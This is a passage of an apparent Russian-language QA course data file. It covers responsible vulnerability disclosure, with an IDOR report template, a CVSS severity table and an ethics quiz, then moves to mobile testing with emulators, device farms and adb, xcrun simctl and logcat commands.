                  code: '1. Заголовок: коротко, что за дыра\n   «IDOR в /api/orders: любой пользователь читает чужие заказы»\n\n2. Классификация (CVSS):\n   CVSS 8.1 (High) — доступ к данным без авторизации\n\n3. Воспроизведение:\n   - Шаги, curl-команда, скриншоты\n   - Тестовые аккаунты A и B\n\n4. Влияние:\n   «Утечка ПДн, штраф по 152-ФЗ, репутационный ущерб»\n\n5. Рекомендация по фиксу:\n   «Проверять ownership ресурса перед возвратом»\n\n6. Срок: 90 дней до публикации (стандарт Google Project Zero)',
                },
                {
                  type: 'list',
                  items: [
                    'Приватный канал: security@company.com, форма bug bounty, PGP-шифрование',
                    'Не публиковать в открытых трекерах/соцсетях до исправления',
                    'Дать время: 30–90 дней — стандарт для серьёзных уязвимостей',
                    'Если компания игнорирует 90+ дней — можно публиковать (это норма индустрии)',
                    'Запросить «спасибо» в release notes (не деньги, если это не bug bounty)',
                  ],
                },
                {
                  type: 'note',
                  text: 'Классический конфликт: «я нашёл, хочу $5000». Если программа bug bounty — да, это законно. Если нет — попытка монетизировать уязвимость без программы называется «шантаж», и это уголовная статья. Разница — в контракте.',
                },
                {
                  type: 'p',
                  text: 'Хороший отчёт об уязвимости отвечает на четыре вопроса: что именно сломано, как воспроизвести, каков реальный ущерб и как чинить. Дальше — процесс: приватный канал, подтверждение получения, триаж, исправление, повторная проверка, согласование публикации. CVSS даёт числовую оценку, но не заменяет описание бизнес-последствий: «доступ к чужим заказам» звучит слабее, чем «утечка адресов и телефонов 40 000 клиентов, штраф по 152-ФЗ». CWE помогает разработчику найти класс проблемы, а не только конкретный эндпоинт.',
                },
                {
                  type: 'table',
                  caption: 'Severity, сроки и ожидания',
                  head: ['CVSS', 'Severity', 'Пример', 'Ориентир по фиксу'],
                  rows: [
                    ['9.0–10.0', 'Critical', 'RCE, массовая утечка без аутентификации', 'часы–дни'],
                    ['7.0–8.9', 'High', 'IDOR на ПДн, обход MFA', 'дни–2 недели'],
                    ['4.0–6.9', 'Medium', 'хранимый XSS в закрытом разделе, слабая CSP', '30 дней'],
                    ['0.1–3.9', 'Low', 'устаревшая библиотека без эксплуатируемого пути', 'по плану релизов'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Шаблон отчёта, который удобно принимать',
                  lang: 'yaml',
                  code: 'title: IDOR в /api/orders — чтение чужих заказов\nowasp: A01\ncwe: 639\ncvss: 8.1 (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N)\naccounts: [qa-a@test, qa-b@test]\nsteps:\n  - login as qa-a, create order, note id\n  - GET /api/orders/{id} with qa-b token\n  - observe 200 and full order body\nimpact: утечка адреса, телефона и состава заказа\nfix: проверять ownership заказа по sub из токена до выборки\nretest: после релиза 2.14, тот же запрос → 403\ncredit: имя или ник по согласованию',
                },
                {
                  type: 'note',
                  text: 'Не публикуйте PoC до исправления и не пытайтесь монетизировать находку вне bug bounty: это выглядит как шантаж и меняет вашу роль с исследователя на вымогателя. Если компания молчит 90 дней, публикация с предупреждением — индустриальная норма, но лучше сначала написать в CERT или в программу раскрытия. Всегда предлагайте повторную проверку: закрытый тикет не равен исправленной уязвимости.',
                },
              ],
            },
            {
              id: 'qa-l47-s5',
              title: 'Проверь себя: этика',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте действие и его этическую оценку',
                pairs: [
                  { left: 'Сообщить security@company.com о найденной уязвимости', right: 'Правильно: responsible disclosure' },
                  { left: 'Опубликовать PoC в Twitter до фикса', right: 'Плохо: раскрывает уязвимость злоумышленникам' },
                  { left: 'Тестировать свой staging без разрешения', right: 'Ок: это ваша система' },
                  { left: 'Тестировать сайт конкурента без разрешения', right: 'Преступление (ст. 272 УК РФ)' },
                ],
                explanation:
                  'Сообщить приватно — правильно. Опубликовать до фикса — безответственно. Свой staging — всегда ок. Чужой сайт без разрешения — преступление. Запомните: «исследовательская» мотивация не оправдывает неправомерный доступ.',
              },
            },
          ],
        },
      ],
    },

    // ─────────────────────────────────────────────
    // m7 — Мобильное тестирование (было qa-m12)
    // ─────────────────────────────────────────────
    {
      id: 'qa-a-m7',
      title: 'Мобильное тестирование',
      lessons: [
        {
          id: 'qa-l48',
          title: 'Чем мобильное тестирование отличается от веба',
          minutes: 20,
          steps: [
            {
              id: 'qa-l48-s1',
              title: 'iOS и Android: два разных мира',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Веб — один браузер, один стек, кое-как предсказуемая среда. Мобильные — две операционные системы с разными парадигмами, тысячи устройств, три способа установки приложения. Тестировщику нужно помнить о различиях, которые невидимы в вебе.',
                },
                {
                  type: 'table',
                  caption: 'iOS vs Android',
                  head: ['Аспект', 'iOS', 'Android'],
                  rows: [
                    ['Устройств на рынке', '~30 моделей, 2–3 размера экрана', '20 000+ моделей, всё разнообразие'],
                    ['Версии ОС', 'Обычно 2–3 актуальные', 'Актуальны 5–7 версий, старые живут годами'],
                    ['Языки', 'Swift, Objective-C', 'Kotlin, Java'],
                    ['IDE', 'Xcode (только macOS)', 'Android Studio (Windows/Mac/Linux)'],
                    ['Эмулятор', 'Simulator (встроен в Xcode)', 'Android Emulator (встроен в Android Studio)'],
                    ['Магазин', 'App Store (строгие правила)', 'Google Play (мягче) + сторонние сторы'],
                    ['Разрешения', 'Спрашивают по одному, в контексте', 'Спрашивают пачкой при старте (можно отклонить)'],
                    ['Кнопка «Назад»', 'Нет (только жест с края)', 'Есть (системная + жест)'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Главная боль Android — фрагментация: разные производители (Samsung, Xiaomi, Huawei) меняют систему, добавляют свои фичи, ломают стандартное поведение. iOS предсказуемее, но версии iOS обновляются агрессивнее — на старой ОС приложение может вести себя иначе.',
                },
                {
                  type: 'p',
                  text: 'Различия платформ глубже, чем язык и IDE. Релизный цикл: iOS проходит ревью App Store (часы–дни, правила меняются), Android публикуется в Play за часы и поддерживает staged rollout. Отсюда разные стратегии: на iOS важнее проверить сборку до отправки, на Android — мониторить поэтапную раскатку и уметь откатиться. Фон: Android душит приложения через Doze и App Standby, iOS ограничивает фоновые режимы и время на фоновые задачи. WebView: на Android обновляется через Play и может отличаться от системного, на iOS WKWebView жёстко привязан к версии ОС.',
                },
                {
                  type: 'table',
                  caption: 'Где платформы ведут себя по-разному',
                  head: ['Область', 'iOS', 'Android', 'Что проверять'],
                  rows: [
                    ['Навигация назад', 'свайп от левого края / кнопка в UI', 'системный жест или кнопка', 'выход из глубокого экрана, сохранение состояния'],
                    ['Разрешения', 'контекстно, ATT отдельно', 'рантайм, гранулярно с 13', 'отказ, отзыв, повторный запрос'],
                    ['Фон', 'background modes, ограниченное время', 'Doze, Standby, WorkManager', 'задачи в фоне, push, синхронизация'],
                    ['Уведомления', 'APNs, разрешение отдельно', 'FCM + каналы с 8', 'каналы, важность, звук, deep link'],
                    ['Обновления', 'ревью, версии ОС быстро', 'фрагментация, старые API', 'min OS, миграция данных'],
                    ['Доступ к файлам', 'sandbox, Files/photo picker', 'scoped storage, SAF', 'импорт, экспорт, выбор фото'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Собрать факты о среде, а не угадывать',
                  lang: 'bash',
                  code: 'adb shell getprop ro.build.version.sdk\nadb shell getprop ro.build.version.release\nadb shell getprop ro.product.model\nadb shell dumpsys webviewupdate | head -5\nadb shell dumpsys package com.example.app | grep -E \'versionName|versionCode\'\n\nxcrun simctl list runtimes\nxcrun simctl list devices available | head -20',
                },
                {
                  type: 'note',
                  text: 'Не переносите выводы между платформами: «на iOS работает» не значит «на Android работает». Отдельный источник багов — вендорные прошивки: Samsung, Xiaomi и Huawei меняют менеджер памяти, уведомления и разрешения. В баг-репорте всегда указывайте модель, версию ОС, сборку приложения и вендора.',
                },
              ],
            },
            {
              id: 'qa-l48-s2',
              title: 'Что добавляется к обычному тестированию',
              type: 'theory',
              blocks: [
                {
                  type: 'list',
                  items: [
                    'Жесты: тап, свайп, долгое нажатие, пинч (zoom), drag-and-drop',
                    'Ориентация: портрет / ландшафт — вёрстка должна перестраиваться',
                    'Прерывания: звонок, SMS, уведомление, будильник — приложение должно пережить',
                    'Разрешения: камера, геолокация, контакты, уведомления — что будет, если отклонить?',
                    'Сеть: Wi-Fi → 4G → 3G → EDGE → airplane mode — потеря и восстановление',
                    'Батарея и нагрев: приложение не должно жечь телефон в фоне',
                    'Установка / обновление / удаление: с сохранением данных и без',
                    'Глубокие ссылки (deep links): открытие из браузера, push, другого приложения',
                    'Push-уведомления: доставка, тап, поведение в фоне и закрытом состоянии',
                  ],
                },
                {
                  type: 'p',
                  text: 'Веб-тестировщику эти пункты часто незнакомы, но именно они — источник реальных багов. «На моём телефоне не работает» обычно про жест, разрешение или прерывание.',
                },
                {
                  type: 'p',
                  text: 'К функциональности добавляется среда жизни приложения: установка и обновление поверх старой версии, холодный и тёплый старт, восстановление после убийства процесса, нагрев и расход батареи, переключение сети, поворот и смена размера окна, локализация и RTL, системные диалоги, буфер обмена, шаринг, встроенные покупки. Часть этих проверок не имеет смысла в вебе: например, обновление с версии трёхмесячной давности или поведение при сворачивании на 30 минут.',
                },
                {
                  type: 'table',
                  caption: 'Измерения мобильного теста',
                  head: ['Измерение', 'Что проверять', 'Инструмент'],
                  rows: [
                    ['Установка', 'чистая установка, обновление, откат, нехватка места', 'adb install, TestFlight, Play internal'],
                    ['Старт', 'холодный/тёплый, время до интерактивности', 'logcat, Displayed, Instruments'],
                    ['Состояние', 'сворачивание, убийство процесса, восстановление', 'developer options, simctl'],
                    ['Сеть', 'Wi-Fi ↔ 4G, медленная сеть, потеря и восстановление', 'network link conditioner, emulator'],
                    ['Экран', 'размеры, плотность, поворот, тёмная тема', 'AVD, Simulator, реальные устройства'],
                    ['Локаль', 'языки, RTL, форматы дат и чисел', 'смена языка системы'],
                    ['Ресурсы', 'батарея, нагрев, память', 'Battery Historian, Xcode Energy'],
                    ['Платежи', 'покупка, отмена, восстановление покупок', 'sandbox-аккаунты сторов'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Быстрые команды для среды',
                  lang: 'bash',
                  code: 'adb shell dumpsys battery | grep -E \'level|temperature|status\'\nadb shell cmd wifi status\nadb shell settings put system accelerometer_rotation 0\nadb shell settings put system user_rotation 1   # ландшафт\nadb shell am force-stop com.example.app         # имитация убийства процесса\nadb shell monkey -p com.example.app -c android.intent.category.LAUNCHER 1\n\nxcrun simctl status_bar booted override --time \'9:41\' --batteryLevel 20 --cellularBars 1',
                },
                {
                  type: 'note',
                  text: '«У меня работает» — не аргумент. Фиксируйте среду воспроизведения: устройство, ОС, сборка, сеть, заряд, локаль. Половина мобильных багов воспроизводится только в конкретной комбинации, и без этих данных разработчик потратит день на «не воспроизводится».',
                },
              ],
            },
            {
              id: 'qa-l48-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Что специфично именно для мобильного тестирования?',
                options: [
                  { id: 'a', text: 'Проверка жестов: свайпы, пинч, долгое нажатие' },
                  { id: 'b', text: 'Обработка звонка во время работы приложения' },
                  { id: 'c', text: 'Проверка адаптивной вёрстки под ширину экрана' },
                  { id: 'd', text: 'Запрос разрешений: камера, геолокация, уведомления' },
                ],
                correct: ['a', 'b', 'd'],
                explanation:
                  'Жесты, прерывания, разрешения — мобильная специфика. Адаптивная вёрстка есть и в вебе. На собеседовании mobile QA ответ на этот вопрос отделяет «читал про тестирование» от «тестировал реально».',
              },
            },
            {
              id: 'qa-l48-s4',
              title: 'Эмулятор vs реальное устройство',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Начинающие тестировщики часто думают: «эмулятор = устройство, зачем покупать телефоны». Это не так. Есть класс багов, которые воспроизводятся только на реальном железе — и наоборот, есть то, что удобнее проверять на эмуляторе.',
                },
                {
                  type: 'table',
                  caption: 'Когда эмулятор, когда устройство',
                  head: ['Ситуация', 'Эмулятор', 'Реальное устройство'],
                  rows: [
                    ['Быстрый смоук после деплоя', '✅', '—'],
                    ['Проверка вёрстки на 5 моделях', '✅ (быстро)', '—'],
                    ['Camera, GPS, биометрия', '⚠️ ограниченно', '✅'],
                    ['Производительность, нагрев', '❌', '✅'],
                    ['Push-уведомления', '⚠️ эмуляция', '✅'],
                    ['Сеть: переключение Wi-Fi → 4G', '⚠️ вручную', '✅ естественно'],
                    ['Реальные баги пользователей', '❌', '✅'],
                  ],
                },
                {
                  type: 'list',
                  items: [
                    'Эмулятор — 80% функциональных проверок и вёрстка',
                    'Реальное устройство — всё, что связано с железом: камера, GPS, батарея, нагрев, биометрия',
                    'Эмулятор не покажет реальную производительность — он на CPU компьютера',
                    'Минимум для тестировщика: 1 iPhone + 1 Android-флагман + 1 бюджетный Android',
                    'Облачные фермы (BrowserStack, Sauce Labs) — для широкой матрицы устройств',
                  ],
                },
                {
                  type: 'note',
                  text: 'Классическая ошибка: «работает на эмуляторе — значит, работает у пользователя». Push-уведомление может не приходить, камера — не открываться, батарея — садиться за час. Эмулятор — для скорости, устройство — для реальности.',
                },
                {
                  type: 'p',
                  text: 'Эмулятор — это виртуальная машина с эмулированными датчиками. Он не покажет реальную производительность: CPU и GPU компьютера не равны телефону, поэтому лаги, нагрев и throttling на нём не воспроизводятся. Камера эмулируется виртуальной сценой, GPS — координатами, биометрия — нажатием, push на Android требует образа с Google Play Services. Зато эмулятор идеален для быстрого смоука, проверки вёрстки на разных размерах, отладки и CI: его можно поднять headless и пересоздать из снапшота.',
                },
                {
                  type: 'table',
                  caption: 'Что где проверять',
                  head: ['Сценарий', 'Эмулятор', 'Реальное устройство', 'Облачная ферма'],
                  rows: [
                    ['Смоук после деплоя', 'быстро', 'медленно', 'избыточно'],
                    ['Вёрстка на 10 размерах', 'удобно', 'дорого', 'хорошо'],
                    ['Камера, GPS, NFC, Bluetooth', 'ограниченно', 'обязательно', 'частично'],
                    ['Производительность и нагрев', 'недостоверно', 'да', 'да'],
                    ['Push при закрытом приложении', 'с оговорками', 'да', 'да'],
                    ['Широкая матрица перед релизом', 'нет', 'выборочно', 'да'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Headless-эмулятор для CI',
                  lang: 'bash',
                  code: 'sdkmanager \'system-images;android-34;google_apis;x86_64\'\navdmanager create avd -n ci_api34 -k \'system-images;android-34;google_apis;x86_64\' -d pixel_7\nemulator -avd ci_api34 -no-window -no-audio -no-boot-anim -gpu swiftshader_indirect -no-snapshot &\nadb wait-for-device\nadb shell \'while [ "$(getprop sys.boot_completed)" != "1" ]; do sleep 2; done\'\nadb install -r app-debug.apk',
                },
                {
                  type: 'note',
                  text: 'Минимальный набор команды: один iPhone, один Android-флагман, один бюджетный Android. Всё остальное закрывается фермой перед релизом. Покупать десять телефонов «на всякий случай» дороже, чем платить за облако по минутам, но реальные устройства незаменимы для камеры, биометрии, тепла и «странных» багов прошивок.',
                },
              ],
            },
            {
              id: 'qa-l48-s5',
              title: 'Проверь себя: где что',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте проверку и оптимальную среду',
                pairs: [
                  { left: 'Вёрстка на 5 размерах экрана', right: 'Эмулятор (быстро)' },
                  { left: 'Camera и GPS', right: 'Реальное устройство (железо)' },
                  { left: 'Производительность и нагрев', right: 'Реальное устройство (нагрузка)' },
                  { left: 'Быстрый смоук после деплоя', right: 'Эмулятор (5 минут)' },
                ],
                explanation:
                  'Вёрстка и смоук — эмулятор (быстро, дёшево). Камера, GPS, производительность — только реальное устройство. Без реального устройства вы не увидите настоящих багов пользователей.',
              },
            },
          ],
        },
        {
          id: 'qa-l49',
          title: 'Инструменты: Android Studio, Xcode, эмуляторы',
          minutes: 30,
          steps: [
            {
              id: 'qa-l49-s1',
              title: 'Android Studio и эмулятор',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Android Studio — официальная IDE для Android от Google. Для тестировщика она нужна ради эмулятора, установки APK и логов. Программировать в ней не обязательно — можно использовать как «эмулятор + logcat».',
                },
                {
                  type: 'list',
                  items: [
                    'Скачать: developer.android.com/studio (бесплатно, Windows/Mac/Linux)',
                    'AVD Manager — управление виртуальными устройствами (эмуляторы)',
                    'Создаём AVD: Pixel 7, Android 14 — типичный современный телефон',
                    'Ставим APK: File → Profile or Debug APK, или adb install app.apk',
                    'Logcat — вкладка с логами (главный инструмент отладки)',
                    'Device File Explorer — файлы приложения: данные, кэш, БД, настройки',
                  ],
                },
                {
                  type: 'note',
                  text: 'Эмулятор требует виртуализации: в BIOS должна быть включена VT-x (Intel) или AMD-V. Без неё Android Emulator будет тормозить или не запустится. В Windows — включите Hyper-V или установите Intel HAXM (старое) / Hyper-V (новое).',
                },
                {
                  type: 'p',
                  text: 'Android Studio для тестировщика — это в первую очередь AVD Manager, logcat и Device File Explorer, но всё то же доступно из командной строки и лучше автоматизируется. sdkmanager ставит образы и платформы, avdmanager создаёт эмуляторы, adb управляет устройством. Полезно знать adb install -r (обновление с сохранением данных), adb uninstall -k (оставить данные), adb shell pm grant/revoke для разрешений, adb shell dumpsys для состояния сервисов и adb exec-out screencap для скриншота.',
                },
                {
                  type: 'code',
                  caption: 'Рабочий набор adb для тестировщика',
                  lang: 'bash',
                  code: 'adb devices -l\nadb install -r -d app.apk                 # -d разрешает downgrade\nadb shell pm list packages | grep example\nadb shell pm grant com.example.app android.permission.CAMERA\nadb shell pm revoke com.example.app android.permission.CAMERA\nadb exec-out screencap -p > screen.png\nadb shell screenrecord --time-limit 20 /sdcard/demo.mp4\nadb shell uiautomator dump /sdcard/ui.xml && adb pull /sdcard/ui.xml\nadb shell dumpsys activity activities | grep mResumedActivity',
                },
                {
                  type: 'table',
                  caption: 'Инструменты Android Studio для теста',
                  head: ['Инструмент', 'Что даёт', 'Когда'],
                  rows: [
                    ['AVD Manager', 'эмуляторы разных API и размеров', 'быстрый смоук, вёрстка'],
                    ['Logcat', 'логи приложения и системы', 'падения, ANR, сеть'],
                    ['Device File Explorer', 'файлы, кэш, БД приложения', 'проверка данных и миграций'],
                    ['Layout Inspector', 'иерархия view и атрибуты', 'вёрстка, локаторы для автотестов'],
                    ['Network Inspector', 'запросы приложения', 'API-баги, таймауты'],
                    ['App Inspection / Database', 'просмотр SQLite', 'целостность данных'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Если эмулятор не стартует, проверьте виртуализацию: VT-x/AMD-V в BIOS, Hyper-V или KVM на Linux. На Apple Silicon нужны arm64-образы. Снапшоты ускоряют запуск, но раз в неделю делайте cold boot с -wipe-data: накопленный мусор в образе даёт баги, которых нет у пользователей.',
                },
              ],
            },
            {
              id: 'qa-l49-s2',
              title: 'Xcode и Simulator (только macOS)',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Xcode — IDE Apple для iOS/macOS. Работает только на Mac. Внутри — Simulator (эмулятор iPhone/iPad). Для тестирования iOS-приложения без Mac не обойтись: облачные сервисы (BrowserStack, Sauce Labs) дают доступ к виртуальным Mac с Xcode за деньги.',
                },
                {
                  type: 'list',
                  items: [
                    'Скачать: apps.apple.com → Xcode (бесплатно, но ~15 ГБ)',
                    'Simulator: Xcode → Open Developer Tool → Simulator',
                    'Устанавливаем .app: перетащить в Simulator, или xcrun simctl install booted app.app',
                    'Console.app — системные логи (аналог logcat для iOS)',
                    'Device & Simulators — управление версиями iOS и моделями',
                  ],
                },
                {
                  type: 'note',
                  text: 'Без Mac тестировать iOS-приложение локально невозможно. Варианты: удалённый Mac (MacStadium, MacinCloud), облачные фермы (BrowserStack, Sauce Labs), или «одолжить Mac у коллеги». Xcode на виртуалке — работает, но медленно и нестабильно.',
                },
                {
                  type: 'p',
                  text: 'Simulator — не эмулятор: он выполняет сборку, скомпилированную под архитектуру Mac, и не воспроизводит реальное железо. Нет сотового модема, Bluetooth, нормальной камеры, датчиков и термальных ограничений; зато есть быстрый запуск, все версии iOS, смена локали, статус-бара и геолокации. xcrun simctl — основной CLI: boot, install, launch, openurl, io screenshot, push, privacy, status_bar. Для тестов на реальном устройстве нужен подписанный билд, а Appium под капотом поднимает WebDriverAgent.',
                },
                {
                  type: 'code',
                  caption: 'Simulator из командной строки',
                  lang: 'bash',
                  code: 'xcrun simctl list devices available\nxcrun simctl boot \'iPhone 15\'\nxcrun simctl install booted MyApp.app\nxcrun simctl launch booted com.example.MyApp\nxcrun simctl io booted screenshot screen.png\nxcrun simctl openurl booted \'myapp://profile/123\'\nxcrun simctl push booted com.example.MyApp push.apns\nxcrun simctl privacy booted grant photos com.example.MyApp\nxcrun simctl spawn booted log stream --predicate \'process == "MyApp"\'',
                },
                {
                  type: 'table',
                  caption: 'Что Simulator не покажет',
                  head: ['Проверка', 'Simulator', 'Реальное устройство'],
                  rows: [
                    ['Производительность и память', 'приблизительно', 'точно'],
                    ['Камера, ARKit, Bluetooth', 'нет или условно', 'да'],
                    ['Push при закрытом приложении', 'условно, через simctl', 'да'],
                    ['Сотовая сеть и переключения', 'нет', 'да'],
                    ['Face ID / Touch ID', 'эмуляция меню', 'да'],
                    ['Нагрев и throttling', 'нет', 'да'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Без Mac локально iOS не протестировать; варианты — Mac в аренду, облачная ферма или CI на macOS-раннерах. Xcode и версия iOS-рантайма должны соответствовать проекту: сборка, собранная новым Xcode, может вести себя иначе на старом рантайме. Перед релизом проверяйте минимум одну старую поддерживаемую iOS.',
                },
              ],
            },
            {
              id: 'qa-l49-s3',
              title: 'Облачные фермы устройств',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Держать 100 телефонов физически невозможно. Облачные сервисы дают доступ к реальным устройствам через браузер: удалённое управление, установка APK/IPA, запуск автотестов параллельно на десятках моделей.',
                },
                {
                  type: 'table',
                  caption: 'Популярные сервисы',
                  head: ['Сервис', 'Плюсы', 'Цена'],
                  rows: [
                    ['BrowserStack', 'Огромный парк (3000+ устройств), хорош для ручного теста', 'От $29/мес'],
                    ['Sauce Labs', 'Мощный для автотестов, хорошая интеграция с CI', 'От $19/мес (по минутам)'],
                    ['Firebase Test Lab', 'Бесплатный для Android, интеграция с Google', 'Бесплатно (ограничения)'],
                    ['AWS Device Farm', 'Для тех, кто уже в AWS, интеграция с их сервисами', 'От $0.17/мин'],
                  ],
                },
                {
                  type: 'p',
                  text: 'На собеседовании спросят: «Как тестируете на разных устройствах?». Правильный ответ: «Эмулятор для 80% задач + 3–5 реальных устройств в офисе для специфики + облачная ферма для широкой матрицы перед релизом». Не «только эмулятор» и не «только BrowserStack».',
                },
                {
                  type: 'note',
                  text: 'Бесплатные альтернативы: Google Firebase Test Lab (Android, ограниченный бесплатный тир), Microsoft App Center (закрывается, но можно успеть), реальные устройства из «ящика» команды. Для стартапа — 3–5 реальных телефонов в офисе дают больше, чем эмулятор.',
                },
                {
                  type: 'p',
                  text: 'Облачная ферма нужна не вместо локальных устройств, а для ширины матрицы. Выбирая сервис, смотрите не на количество телефонов, а на: реальные устройства или виртуалки, доступные версии ОС, параллельные сессии и их стоимость, поддержку Appium/XCUITest, загрузку приложений и тестов, видео и логи сессии, сетевые профили, приватные устройства и регион хранения данных. Для регресса перед релизом важна воспроизводимость: одна и та же модель и версия ОС должна быть доступна в следующий раз.',
                },
                {
                  type: 'table',
                  caption: 'Критерии выбора фермы',
                  head: ['Критерий', 'На что смотреть', 'Риск'],
                  rows: [
                    ['Парк', 'реальные устройства, актуальные ОС', 'виртуалки без камеры и сенсоров'],
                    ['Параллельность', 'сколько сессий в тарифе', 'очередь вместо экономии времени'],
                    ['Автотесты', 'Appium, XCUITest, Espresso', 'поддержка только ручного режима'],
                    ['Данные', 'регион, удаление после сессии', 'ПДн в чужом облаке'],
                    ['Интеграция', 'REST API, плагины CI', 'ручная загрузка каждого билда'],
                    ['Цена', 'минуты, параллельные слоты', 'простой оплаченных слотов'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Загрузка приложения и запуск из CI (общая схема)',
                  lang: 'bash',
                  code: '# BrowserStack: загрузить APK и получить app_url\ncurl -u "$BS_USER:$BS_KEY" -X POST https://api-cloud.browserstack.com/app-automate/upload -F \'file=@app-debug.apk\'\n\n# Firebase Test Lab: Robo-тест по APK\ngcloud firebase test android run --type robo --app app-debug.apk --device model=Pixel7,version=34,locale=en,orientation=portrait\n\n# AWS Device Farm: запуск тестового пакета\naws devicefarm schedule-run --project-arn "$PROJECT" --app-arn "$APP" --device-pool-arn "$POOL" --test type=APPIUM_PYTHON,testPackageArn="$TESTS"',
                },
                {
                  type: 'note',
                  text: 'Стоимость фермы растёт от минут и параллельных слотов, а не от количества устройств. Гоняйте в облаке только то, что требует ширины матрицы: смоук на 5–8 моделях и специфичные проверки. Полный регресс держите на двух эталонных устройствах и эмуляторах, иначе счёт за облако превысит стоимость собственного парка.',
                },
              ],
            },
            {
              id: 'qa-l49-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Что из перечисленного НЕ проверить на эмуляторе?',
                options: [
                  { id: 'a', text: 'Вёрстку на разных размерах экрана' },
                  { id: 'b', text: 'Производительность и нагрев устройства' },
                  { id: 'c', text: 'Работу с клавиатурой' },
                  { id: 'd', text: 'Базовую навигацию по приложению' },
                ],
                correct: ['b'],
                explanation:
                  'Эмулятор работает на железе компьютера, а не телефона. Он не покажет реальную производительность, нагрев, расход батареи. Это можно проверить только на реальном устройстве. Вёрстка и навигация — можно и на эмуляторе.',
              },
            },
            {
              id: 'qa-l49-s5',
              title: 'Проверь себя: инструменты',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте инструмент и его назначение',
                pairs: [
                  { left: 'Android Studio + AVD', right: 'Эмулятор Android-устройства' },
                  { left: 'Xcode + Simulator', right: 'Эмулятор iOS-устройства' },
                  { left: 'BrowserStack / Sauce Labs', right: 'Облачная ферма реальных устройств' },
                  { left: 'adb', right: 'CLI для управления Android-устройством и эмулятором' },
                ],
                explanation:
                  'Android Studio — эмулятор Android. Xcode — эмулятор iOS. Облачные фермы — реальные устройства через браузер. adb — CLI для установки APK, логов, shell. На собеседовании junior mobile QA — это база.',
              },
            },
          ],
        },
        {
          id: 'qa-l50',
          title: 'Логи и отладка: logcat, Console, DevTools',
          minutes: 25,
          steps: [
            {
              id: 'qa-l50-s1',
              title: 'Android: logcat',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'logcat — главный инструмент отладки на Android. Это поток системных логов: приложение, система, сеть, ошибки. Через Android Studio или adb. Когда приложение упало или ведёт себя странно — logcat первым делом.',
                },
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'adb logcat: основные команды',
                  code: '# Всё в консоль\nadb logcat\n\n# Только ошибки и предупреждения\nadb logcat *:E *:W\n\n# Только логи конкретного приложения (нужен PID)\nadb shell pidof com.example.app\nadb logcat --pid=<PID>\n\n# Фильтр по тегу\nadb logcat -s MyAppTag\n\n# Сохранить в файл (для бага-репорта)\nadb logcat -d > logcat.txt\n\n# Очистить перед воспроизведением бага\nadb logcat -c',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Уровни логов',
                  code: 'V — Verbose  (всё подряд, для отладки)\nD — Debug    (отладочная информация)\nI — Info     (информационные сообщения)\nW — Warning  (предупреждения, но не падение)\nE — Error    (ошибки приложения)\nF — Fatal    (критические, приложение упало)',
                },
                {
                  type: 'list',
                  items: [
                    'Перед воспроизведением бага: adb logcat -c (очистить)',
                    'Воспроизвести баг',
                    'adb logcat -d > log.txt (сохранить в файл)',
                    'В файле искать: E, Fatal, stack trace, имя пакета',
                    'Приложить лог к баг-репорту — разработчик скажет спасибо',
                  ],
                },
                {
                  type: 'p',
                  text: 'logcat — не один поток, а несколько буферов: main (приложение), system (системные сервисы), crash (фатальные исключения), events, kernel. По умолчанию вы видите смесь, поэтому фильтруйте: -b crash после падения, --pid для конкретного процесса, -s TAG для тега, -v threadtime чтобы видеть поток и время. Для разбора ANR нужны traces из /data/anr, для «приложение умерло в фоне» — dmesg и lowmemorykiller, для общего состояния — bugreport. Логи могут содержать токены, email и телефоны: перед прикреплением к тикету проверяйте и вычищайте персональные данные.',
                },
                {
                  type: 'code',
                  caption: 'Фильтры, которые нужны в реальном разборе',
                  lang: 'bash',
                  code: 'adb logcat -c\nadb logcat -v threadtime -b main,system -s MyApp:V AndroidRuntime:E\nadb logcat -d -b crash\nadb shell pidof com.example.app\nadb logcat --pid=$(adb shell pidof com.example.app) -v threadtime\nadb shell dumpsys activity processes | grep -i anr\nadb shell dumpsys dropbox --print data_app_anr | head -50\nadb bugreport bugreport.zip\nadb logcat -G 16M   # увеличить кольцевой буфер',
                },
                {
                  type: 'table',
                  caption: 'Буферы и источники',
                  head: ['Источник', 'Что содержит', 'Когда использовать'],
                  rows: [
                    ['main', 'логи приложения', 'отладка сценария'],
                    ['system', 'ActivityManager, WindowManager, permissions', 'ANR, запуск, разрешения'],
                    ['crash', 'фатальные исключения и stack trace', 'падение приложения'],
                    ['events', 'системные события (ами, жизненный цикл)', 'последовательность событий'],
                    ['/data/anr', 'трейсы потоков на момент ANR', 'зависание UI'],
                    ['bugreport', 'снимок всей системы', 'сложный баг, эскалация'],
                  ],
                },
                {
                  type: 'note',
                  text: 'В релизной сборке не должно быть verbose-логов с полезной нагрузкой. Проверяйте это как отдельный тест: запустите сценарий и поищите в logcat токены, пароли, номера карт. Найденный в логах токен — такая же уязвимость, как утечка в ответе API.',
                },
              ],
            },
            {
              id: 'qa-l50-s2',
              title: 'iOS: Console и Xcode',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'На iOS логи смотрят через Console.app (системные) или Xcode (логи приложения). Если приложение установлено на тестовом устройстве без подключения к Xcode — Console.app. Если запущено из Xcode — прямо в IDE.',
                },
                {
                  type: 'list',
                  items: [
